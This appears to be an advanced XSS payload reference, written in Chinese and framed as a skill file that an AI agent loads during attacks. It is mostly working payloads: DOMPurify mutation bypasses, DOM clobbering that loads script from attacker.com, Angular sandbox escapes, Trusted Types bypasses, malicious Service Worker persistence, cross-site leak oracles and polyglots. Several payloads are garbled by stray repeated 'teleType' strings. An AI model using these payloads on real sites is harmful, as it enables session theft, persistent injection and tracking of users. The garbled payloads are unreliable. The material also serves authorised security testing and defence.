# 高级 XSS 技巧 — 补充参考

> **加载触发**：当 Agent 需要核心 SKILL.md 之外的现代框架 XSS、mXSS、DOM Clobbering、Trusted Types 绕过，或 Service Worker 持久化技术时加载。

## 1. mXSS（变异型 XSS）

浏览器的 HTML 解析器"修复"标记的方式与净化器的预期不一致，导致看起来无害的 HTML 在插入 DOM 之后变异为可执行载荷。

### 核心机制
净化器解析 HTML → 产出安全输出 → 浏览器在 `innerHTML` 赋值时重新解析 → 变异产生可执行节点。

### DOMPurify 绕过模式

**命名空间混淆（SVG/MathML → HTML 回切上下文）：**
```html
<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;/mglyph&gt;&lt;img src=1 onerror=alert(1)&gt;">
```
解析器把内容当作 MathML，但浏览器在 `<mtext>` 内部切回 HTML 集成点，导致 `<img>` 变为可执行。

**`<noscript>` 解析差异：**
```html
<noscript><style></noscript><img src=x onerror=alert(1)>
```
DOMPurify（脚本启用状态）认为 `<style>` 吞掉了后面所有内容。而 `scripting=false` 上下文的浏览器把 `<img>` 视为兄弟节点。

**表单 / 表格重构：**
```html
<form><math><mtext></form><form><mglyph><svg><mpath><set attributeName=onmouseover to=alert(1)>
```
浏览器的树构建器会自动闭合第一个 form 并重构结构，产生意料之外的活元素。

### 关键原则
测试方式：净化器输出 → `element.innerHTML = sanitized` → 检查实际 DOM。若实际 DOM 与净化器预期的树不同，就存在变异型 XSS 的可能。
## 2. DOM Clobbering

通过注入带特定 `id` 或 `name` 属性的 HTML 元素，覆盖 JavaScript 变量 / 属性。

### 基础覆盖
```html
<!-- 覆盖 window.x -->
<img id=x>
<!-- 此时 window.x === 该 <img> 元素 -->

<!-- 覆盖嵌套属性：window.x.y -->
<form id=x><img id=y></form>
<!-- window.x.y === 该 <img> 元素 -->

<!-- 通过 <a> 的 href 覆盖 window.x.y（toString = href） -->
<a id=x href="javascript:alert(1)">
<!-- String(window.x) === "javascript:alert(1)" -->
```

### HTMLCollection 覆盖（类数组）
```html
<a id=x>1</a><a id=x>2</a>
<!-- window.x 是 HTMLCollection [a, a] -->
<!-- 可访问 window.x[0]、window.x[1] -->
```

### 深层属性覆盖（3 层及以上）
```html
<form id=x name=y><input id=z></form>
<!-- document.x.y.z 存在 -->
```

### 利用模式
若代码执行 `if (window.config) { url = window.config.url; }` 而 `config` 未定义：
```html
<a id=config href="https://attacker.com/evil.js">
```
代码随后就会加载攻击者控制的 URL。

### 防御检查
使用 `typeof x !== 'undefined'` 或 `x instanceof Object` 的代码有时仍可被绕过，因为 DOM 元素本身就是对象。
## 3. 现代框架 XSS

### React
- `dangerouslySetInnerHTML={{__html: userInput}}` — 若 userInput 未净化则直接 XSS
- `<a>` 上的 `href={userInput}` — React 不会拦截 `javascript:` 协议
- SSR hydration 不一致 — 服务端渲染的 HTML 与客户端预期不同，可能产生悬空标记
- 在 `useEffect` 中对用户数据调用 `eval()`

### Vue.js
- `v-html="userInput"` — 等价于 innerHTML，无净化
- SSR 模式下通过 `{{ }}` 造成服务端模板注入
- `v-bind:href` / `:href` 接受 `javascript:` URI
- 组件 `is` 属性接收用户输入 → 动态组件注入

### Angular
- `bypassSecurityTrustHtml()` / `bypassSecurityTrustUrl()` — 显式标记为可信
- Angular Universal SSR 模板注入
- `[innerHTML]` 绑定配合被绕过的净化器
- 老版本 Angular.js（1.x）的沙箱逃逸对遗留应用仍然有效：
```
{{constructor.constructor('alert(1)')()}}
{{'a]'.constructor.prototype.charAt=[].join;$eval('x=1}alert(1)//')}}
```

### Next.js / Nuxt
- `getServerSideProps` 返回未净化数据，再由 `dangerouslySetInnerHTML` 渲染
- API 路由回显输入而不做编码
- `_document.js` 自定义 head 注入
## 4. Trusted Types 绕过

Trusted Types 强制 DOM XSS 汇聚点只接受类型化对象，而非原始字符串。绕过需要找到一个策略或汇聚点的缺口。

### 寻找绕过路径
1. **存在默认策略** — 查找 `trustedTypes.createPolicy('default', ...)` 且净化很弱
2. **策略直通** — `createHTML: (s) => s` 等于关闭防护
3. **未被 TT 覆盖的汇聚点** — `document.cookie`、`window.name`、`location.href`（导航类汇聚点）
4. **`eval` 类型策略** — 若 `createScript` 允许任意内容
5. **用 DOM clobbering 覆盖策略名** — 若检查不严，可覆盖 `trustedTypes`

### 不受 TT 保护的汇聚点
```javascript
window.name = payload;       // 跨导航持久存在
document.cookie = payload;   // cookie 注入
location.href = payload;     // 基于导航的 XSS
location.hash = payload;     // 片段注入
window.open(payload);        // 带 javascript: 的弹窗
```

### 策略滥用
```javascript
// 若某策略只做基础标签剥离，遗漏了事件处理器：
const p = trustedTypes.createPolicy('sanitize', {
  createHTML: s => s.replace(/<script>/gi, '')
});
// 绕过：<img onerror=alert(1) src=x>
```## 5. Service Worker XSS 持久化

### 注册恶意 Service Worker
若 XSS 可执行脚本，且作用域允许注册 SW：
```javascript
navigator.serviceWorker.register('/sw.js', {scope: '/'})
```

### 通过 importScripts 构建自包含 SW
```javascript
// 若你能控制一个 JS 文件，或可通过上传注入：
self.addEventListener('fetch', e => {
  if (e.request.url.includes('/target-page')) {
    e.respondWith(new Response('<script>alert(document.cookie)</script>', 
      {headers: {'Content-Type': 'text/html'}}));
  }
});
```

### 持久化价值
- XSS 载荷被清理 / 修补后，SW 依然存在
- 拦截作用域内所有 fetch 请求
- 在 SW 被注销之前，可注入每一次页面加载
- 能扛住页面刷新、标签页关闭后重新打开

### 前提条件
- HTTPS（或 localhost）
- SW 脚本必须与页面同源，且 content-type 为合法的 JS
- 作用域被限制在 SW 脚本所在目录及其子目录
## 6. PDF/SVG/XML XSS 载体

### PDF XSS（浏览器内的 Adobe Reader）
```
/page.pdf#a]%0d/teleType(alert(1))%0d[/a
```

### SVG 多语言载荷
```xml
<?xml version="1.0"?>
<svg xmlns="http://www.w3.org/2000/svg">
  <foreignObject>
    <body xmlns="http://www.w3.org/1999/xhtml">
      <script>alert(1)</script>
    </body>
  </foreignObject>
</svg>
```

### SVG `<use>` 外部引用
```html
<svg><use href="https://attacker.com/evil.svg#xss"></use></svg>
```

### MathML XSS
```html
<math><maction actiontype="statusline#" xlink:href="javascript:alert(1)">click</maction></math>
```## 7. XS-Leaks 与侧信道（进阶）

### 基于时序的探测
```javascript
// 判断用户是否已登录目标站点
let t0 = performance.now();
fetch('https://target.com/api/me', {mode: 'no-cors'});
let t1 = performance.now();
// 已认证的响应更大/更慢 → 形成时序预言机
```

### 框架计数
```javascript
let w = window.open('https://target.com/search?q=SECRET');
setTimeout(() => {
  // w.length = 响应中的 iframe 数量
  // 结果条数不同 → iframe 数量不同 → 形成预言机
  console.log(w.length);
}, 2000);
```

### 错误事件预言机
```javascript
// 仅已登录用户的图片才能加载成功
let img = new Image();
img.onload = () => { /* 用户已登录 */ };
img.onerror = () => { /* 用户未登录 */ };
img.src = 'https://target.com/avatar.png';
```

### 缓存探测
```javascript
// 判断资源是否已被缓存（= 用户访问过目标页面）
let t0 = performance.now();
fetch('https://target.com/static/logo.png', {cache: 'force-cache', mode: 'no-cors'});
let t1 = performance.now();
// 已缓存：快。未缓存：慢。
```## 8. 多语言 XSS 载荷

可在多种上下文中同时生效的单条载荷：

```
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%%0teleType%0teleType1teleType22teleType33teleType44teleType55teleType66teleType77[7teleType]teleType8teleType9teleType0teleType/teleType*'teleType"*/
</teleType>%0teleType<teleType>alert(1)</teleType>

javascript:"/*'/*`/*--></noscript></title></textarea></style></template></noembed></script><html " onmouseover=/*<svg/*/onload=alert()//>

-->'"/></sCript><dETAILS/+/teleType/+=teleType/OnToggle=alert()>

'"-->]]>*/</script></style></title></textarea><!--<p class="--><img src=x onerror=alert()>">
```## 9. 浏览器特有技巧

### Chrome 特有
- `<svg><animate onbegin=alert(1) attributeName=x dur=1s>` — 动画事件
- `<template>` 内容中 Blink 特有的解析行为

### Firefox 特有  
- `<math><mrow xlink:type="simple" xlink:href="javascript:alert(1)">click</mrow></math>`
- `-moz-binding` CSS（已废弃，但遗留系统中偶尔仍存在）

### Safari 特有
- `<input onfocus=alert(1) autofocus type=search incremental=true>`
- WebKit 特有的 `<marquee>` 事件处理器
